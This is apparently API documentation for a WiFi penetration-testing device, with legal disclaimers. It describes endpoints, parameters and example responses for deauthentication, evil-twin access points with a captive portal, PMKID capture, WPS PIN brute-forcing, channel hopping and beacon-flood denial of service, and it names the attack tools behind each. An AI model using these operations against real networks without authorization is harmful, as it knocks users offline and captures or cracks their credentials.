# Attack API Documentation

## Overview
The Attack API provides endpoints for executing authorized offensive security operations against WiFi access points. All operations require proper authentication and authorization.

## ⚠️ Legal and Ethical Use

**CRITICAL**: These endpoints are designed for **AUTHORIZED SECURITY TESTING ONLY**.

- ✅ Use only on networks you own or have explicit written authorization to test
- ✅ Comply with all local, state, and federal laws and regulations
- ✅ Document all testing activities
- ✅ Follow professional ethical standards (PTES, OWASP)

**Unauthorized use is ILLEGAL and may result in criminal prosecution.**

## Base URL

```
http://YOUR_DEVICE_IP:PORT/api
```

## Authentication

All requests require authentication via Bearer token:

```http
Authorization: Bearer YOUR_API_KEY
```

## Endpoints

### 1. Execute Attack

Execute an offensive security operation against a target access point.

**Endpoint**: `POST /attack`

**Request Headers**:
```http
Authorization: Bearer YOUR_API_KEY
Content-Type: application/json
```

**Request Body**:
```json
{
  "attack_type": "string",
  "target_bssid": "string",
  "parameters": {
    // Attack-specific parameters
  }
}
```

**Response**:
```json
{
  "status": "success|error",
  "attack_type": "string",
  "message": "string",
  "details": {
    // Attack-specific results
  },
  "timestamp": "ISO 8601 timestamp"
}
```

**Status Codes**:
- `200 OK`: Attack initiated successfully
- `400 Bad Request`: Invalid parameters
- `401 Unauthorized`: Missing or invalid API key
- `403 Forbidden`: Insufficient permissions
- `500 Internal Server Error`: Server error during attack execution

---

## Attack Types

### 1. Deauthentication Attack

**Purpose**: Disconnect clients from target AP to capture WPA/WPA2 handshakes.

**Attack Type**: `"Deauthentication"`

**Parameters**:
```json
{
  "target_client": "MAC address or FF:FF:FF:FF:FF:FF",
  "packet_count": "number (1-100)",
  "reason_code": "number (1-65535)"
}
```

**Example Request**:
```json
POST /attack
{
  "attack_type": "Deauthentication",
  "target_bssid": "A4:91:B1:2C:5D:7E",
  "parameters": {
    "target_client": "B8:27:EB:4A:3C:2D",
    "packet_count": 10,
    "reason_code": 7
  }
}
```

**Example Response**:
```json
{
  "status": "success",
  "attack_type": "Deauthentication",
  "message": "Deauthentication attack completed",
  "details": {
    "target_bssid": "A4:91:B1:2C:5D:7E",
    "target_client": "B8:27:EB:4A:3C:2D",
    "packets_sent": 10,
    "packets_acknowledged": 10,
    "duration_ms": 150
  },
  "timestamp": "2026-01-15T08:30:45Z"
}
```

**Reason Codes**:
- `1`: Unspecified reason
- `2`: Previous authentication no longer valid
- `3`: Deauthenticated because sending STA is leaving
- `4`: Disassociated due to inactivity
- `5`: Disassociated because AP is unable to handle all currently associated STAs
- `6`: Class 2 frame received from nonauthenticated STA
- `7`: Class 3 frame received from nonassociated STA (most common)
- `8`: Disassociated because sending STA is leaving BSS

**Use Cases**:
- WPA/WPA2 handshake capture
- Client behavior testing
- Network stress testing

---

### 2. Evil Twin Attack

**Purpose**: Create rogue access point with same SSID to intercept client connections.

**Attack Type**: `"Evil Twin"`

**Parameters**:
```json
{
  "interface": "string (e.g., wlan0)",
  "channel": "number (1-165)",
  "ssid": "string (optional, defaults to target SSID)",
  "encryption": "open|wpa2|wpa3 (optional)"
}
```

**Example Request**:
```json
POST /attack
{
  "attack_type": "Evil Twin",
  "target_bssid": "A4:91:B1:2C:5D:7E",
  "parameters": {
    "interface": "wlan0",
    "channel": 36,
    "encryption": "open"
  }
}
```

**Example Response**:
```json
{
  "status": "success",
  "attack_type": "Evil Twin",
  "message": "Evil twin access point started",
  "details": {
    "rogue_bssid": "AA:BB:CC:DD:EE:FF",
    "ssid": "SecureNet_5G",
    "channel": 36,
    "interface": "wlan0",
    "dhcp_range": "192.168.10.10-192.168.10.100",
    "captive_portal": "http://192.168.10.1"
  },
  "timestamp": "2026-01-15T08:35:20Z"
}
```

**Use Cases**:
- MITM attacks (authorized)
- Credential harvesting (pentesting)
- Client behavior analysis
- Security awareness training

---

### 3. PMKID Capture

**Purpose**: Capture PMKID for offline password cracking without client disruption.

**Attack Type**: `"PMKID Capture"`

**Parameters**:
```json
{
  "timeout": "number (seconds, 1-3600)",
  "interface": "string (optional, auto-detects if not provided)"
}
```

**Example Request**:
```json
POST /attack
{
  "attack_type": "PMKID Capture",
  "target_bssid": "A4:91:B1:2C:5D:7E",
  "parameters": {
    "timeout": 300,
    "interface": "wlan0mon"
  }
}
```

**Example Response**:
```json
{
  "status": "success",
  "attack_type": "PMKID Capture",
  "message": "PMKID captured successfully",
  "details": {
    "target_bssid": "A4:91:B1:2C:5D:7E",
    "ssid": "SecureNet_5G",
    "pmkid": "2582a8281bf9d4308d6f5731d0e61c61",
    "pmkid_hex": "2582a8281bf9d4308d6f5731d0e61c61*a491b12c5d7e*b827eb4a3c2d*536563757265",
    "capture_time": 45,
    "file_path": "/captures/pmkid_A4-91-B1-2C-5D-7E_2026-01-15_08-40-15.pcap",
    "hashcat_format": "WPA*02*2582a8281bf9d4308d6f5731d0e61c61*a491b12c5d7e*b827eb4a3c2d*536563757265..."
  },
  "timestamp": "2026-01-15T08:40:15Z"
}
```

**Use Cases**:
- Stealth handshake capture
- Password strength auditing
- WPA2/WPA3 security testing

**Advantages**:
- No client disruption
- Single EAPOL frame needed
- Faster than deauth method
- Works on modern routers

---

### 4. WPS PIN Attack

**Purpose**: Brute force WPS PIN to recover WPA/WPA2 passphrase.

**Attack Type**: `"WPS PIN Attack"`

**Parameters**:
```json
{
  "interface": "string (e.g., wlan0)",
  "delay": "number (seconds between attempts, 0.5-5)",
  "timeout": "number (seconds, 60-36000)",
  "pixie_dust": "boolean (try Pixie Dust attack first)"
}
```

**Example Request**:
```json
POST /attack
{
  "attack_type": "WPS PIN Attack",
  "target_bssid": "A4:91:B1:2C:5D:7E",
  "parameters": {
    "interface": "wlan0",
    "delay": 1,
    "timeout": 7200,
    "pixie_dust": true
  }
}
```

**Example Response**:
```json
{
  "status": "success",
  "attack_type": "WPS PIN Attack",
  "message": "WPS PIN cracked successfully",
  "details": {
    "target_bssid": "A4:91:B1:2C:5D:7E",
    "ssid": "SecureNet_5G",
    "wps_pin": "12345670",
    "wpa_passphrase": "MySecurePassword123",
    "attempts": 3456,
    "duration_seconds": 3600,
    "method": "pixie_dust",
    "ap_manufacturer": "TP-Link",
    "ap_model": "TL-WR841N"
  },
  "timestamp": "2026-01-15T09:45:20Z"
}
```

**Method Types**:
- `pixie_dust`: Exploit weak RNG (very fast, 1-30 seconds)
- `brute_force`: Try all PINs (slow, 2-10 hours)

**Use Cases**:
- WPS vulnerability assessment
- Router security testing
- Passphrase recovery (authorized)

---

### 5. Channel Hop

**Purpose**: Monitor target AP's channel for packet capture.

**Attack Type**: `"Channel Hop"`

**Parameters**:
```json
{
  "interface": "string (must be in monitor mode)",
  "hop_interval": "number (milliseconds, 100-5000)",
  "duration": "number (seconds, optional)"
}
```

**Example Request**:
```json
POST /attack
{
  "attack_type": "Channel Hop",
  "target_bssid": "A4:91:B1:2C:5D:7E",
  "parameters": {
    "interface": "wlan0mon",
    "hop_interval": 500,
    "duration": 300
  }
}
```

**Example Response**:
```json
{
  "status": "success",
  "attack_type": "Channel Hop",
  "message": "Channel monitoring started",
  "details": {
    "target_bssid": "A4:91:B1:2C:5D:7E",
    "channel": 36,
    "frequency": 5180,
    "interface": "wlan0mon",
    "monitoring_duration": 300,
    "capture_file": "/captures/monitor_channel36_2026-01-15_09-50-00.pcap"
  },
  "timestamp": "2026-01-15T09:50:00Z"
}
```

**Use Cases**:
- Pre-attack channel locking
- Targeted packet capture
- Handshake monitoring

---

### 6. Beacon Flood

**Purpose**: Create denial of service with fake beacon frames.

**Attack Type**: `"Beacon Flood"`

**Parameters**:
```json
{
  "interface": "string (monitor mode)",
  "ssid_count": "number (1-1000)",
  "beacon_rate": "number (frames per second, 10-1000)",
  "duration": "number (seconds, 1-3600)",
  "channel": "number (optional, current if not specified)"
}
```

**Example Request**:
```json
POST /attack
{
  "attack_type": "Beacon Flood",
  "target_bssid": "A4:91:B1:2C:5D:7E",
  "parameters": {
    "interface": "wlan0mon",
    "ssid_count": 100,
    "beacon_rate": 50,
    "duration": 60,
    "channel": 36
  }
}
```

**Example Response**:
```json
{
  "status": "success",
  "attack_type": "Beacon Flood",
  "message": "Beacon flood completed",
  "details": {
    "target_channel": 36,
    "ssids_generated": 100,
    "total_beacons_sent": 3000,
    "duration_seconds": 60,
    "beacon_rate_actual": 50,
    "interface": "wlan0mon"
  },
  "timestamp": "2026-01-15T10:00:45Z"
}
```

**Use Cases**:
- DoS testing
- Client WiFi scanner stress testing
- IDS/IPS testing

---

## Error Responses

### Invalid Parameters
```json
{
  "status": "error",
  "error_code": "INVALID_PARAMETERS",
  "message": "Invalid packet_count: must be between 1 and 100",
  "details": {
    "field": "packet_count",
    "provided_value": 150,
    "valid_range": "1-100"
  },
  "timestamp": "2026-01-15T10:05:30Z"
}
```

### Authentication Error
```json
{
  "status": "error",
  "error_code": "UNAUTHORIZED",
  "message": "Invalid or missing API key",
  "timestamp": "2026-01-15T10:06:15Z"
}
```

### Attack Execution Error
```json
{
  "status": "error",
  "error_code": "EXECUTION_FAILED",
  "message": "Failed to execute attack: Interface wlan0 not found",
  "details": {
    "attack_type": "Deauthentication",
    "target_bssid": "A4:91:B1:2C:5D:7E",
    "error_detail": "Network interface wlan0 does not exist or is not in monitor mode"
  },
  "timestamp": "2026-01-15T10:07:00Z"
}
```

### Target Not Found
```json
{
  "status": "error",
  "error_code": "TARGET_NOT_FOUND",
  "message": "Target access point not found",
  "details": {
    "target_bssid": "A4:91:B1:2C:5D:7E",
    "suggestion": "Ensure the target AP is in range and the BSSID is correct"
  },
  "timestamp": "2026-01-15T10:08:45Z"
}
```

## Rate Limiting

To prevent abuse, attack endpoints are rate-limited:

- **Deauthentication**: Max 10 requests per minute per target
- **Evil Twin**: Max 5 requests per hour
- **PMKID Capture**: Max 10 requests per hour per target
- **WPS PIN Attack**: Max 3 requests per day per target
- **Channel Hop**: Max 20 requests per hour
- **Beacon Flood**: Max 5 requests per hour

Exceeding rate limits returns:
```json
{
  "status": "error",
  "error_code": "RATE_LIMIT_EXCEEDED",
  "message": "Rate limit exceeded for Deauthentication attack",
  "details": {
    "limit": "10 requests per minute",
    "retry_after": 45
  },
  "timestamp": "2026-01-15T10:10:00Z"
}
```

## Best Practices

### 1. Authorization Verification
Always verify authorization before executing attacks:
```bash
# Check authorization documentation
curl -X GET http://device/api/authorization/verify \
  -H "Authorization: Bearer YOUR_API_KEY"
```

### 2. Parameter Validation
Validate all parameters before sending:
- BSSID format: `AA:BB:CC:DD:EE:FF`
- Packet counts: Reasonable values (1-100 for deauth)
- Timeouts: Appropriate for attack type
- Interface names: Valid and in monitor mode

### 3. Error Handling
Implement proper error handling:
```javascript
try {
  const response = await executeAttack(userId, attackType, bssid, params);
  if (response.status === 'success') {
    // Handle success
  } else {
    // Handle error
  }
} catch (error) {
  // Handle network/API errors
}
```

### 4. Logging
Log all attack executions for audit trail:
- Timestamp
- Attack type
- Target BSSID
- Parameters used
- Result/outcome
- Authorization reference

## Security Considerations

### API Key Protection
- Store API keys securely (never in code)
- Use environment variables or secure vaults
- Rotate keys regularly
- Revoke compromised keys immediately

### Attack Monitoring
- Log all attack requests
- Monitor for unauthorized usage
- Implement alerting for suspicious patterns
- Review logs regularly

### Network Segmentation
- Isolate attack device on separate network
- Use VPN for remote access
- Implement firewall rules
- Restrict API access by IP

## Required Tools

Backend device must have these tools installed:

| Attack Type | Required Tools |
|-------------|----------------|
| Deauthentication | aireplay-ng, aircrack-ng suite |
| Evil Twin | hostapd, dnsmasq, iptables |
| PMKID Capture | hcxdumptool, hcxtools |
| WPS PIN | reaver, bully, pixiewps |
| Channel Hop | iwconfig, airmon-ng |
| Beacon Flood | mdk3, mdk4 |

## Testing

### Test Attack Execution (Safe)
Use test mode for validation without actual attack:
```json
POST /attack
{
  "attack_type": "Deauthentication",
  "target_bssid": "A4:91:B1:2C:5D:7E",
  "parameters": {
    "target_client": "FF:FF:FF:FF:FF:FF",
    "packet_count": 1
  },
  "test_mode": true
}
```

Test mode response:
```json
{
  "status": "success",
  "test_mode": true,
  "message": "Attack validation successful (not executed)",
  "details": {
    "parameters_valid": true,
    "target_reachable": true,
    "tools_available": true,
    "estimated_duration": 150
  }
}
```

## Compliance

### Legal Requirements
- Maintain authorization documentation
- Log all activities
- Follow local laws and regulations
- Report findings responsibly

### Professional Standards
- PTES (Penetration Testing Execution Standard)
- OWASP Testing Guide
- NIST Cybersecurity Framework
- CIS Controls

## Support

### Troubleshooting
See `AP_DETAIL_FEATURE.md` for detailed troubleshooting guide.

### Common Issues
1. **Interface not in monitor mode**: Run `airmon-ng start wlan0`
2. **Permission denied**: Run with root/sudo
3. **Tool not found**: Install required tools
4. **Rate limit exceeded**: Wait for cooldown period

---

**Version**: 1.0.0  
**Last Updated**: January 2026  
**Status**: Production Ready ✅

**⚠️ Remember**: Always obtain proper authorization before testing any network.
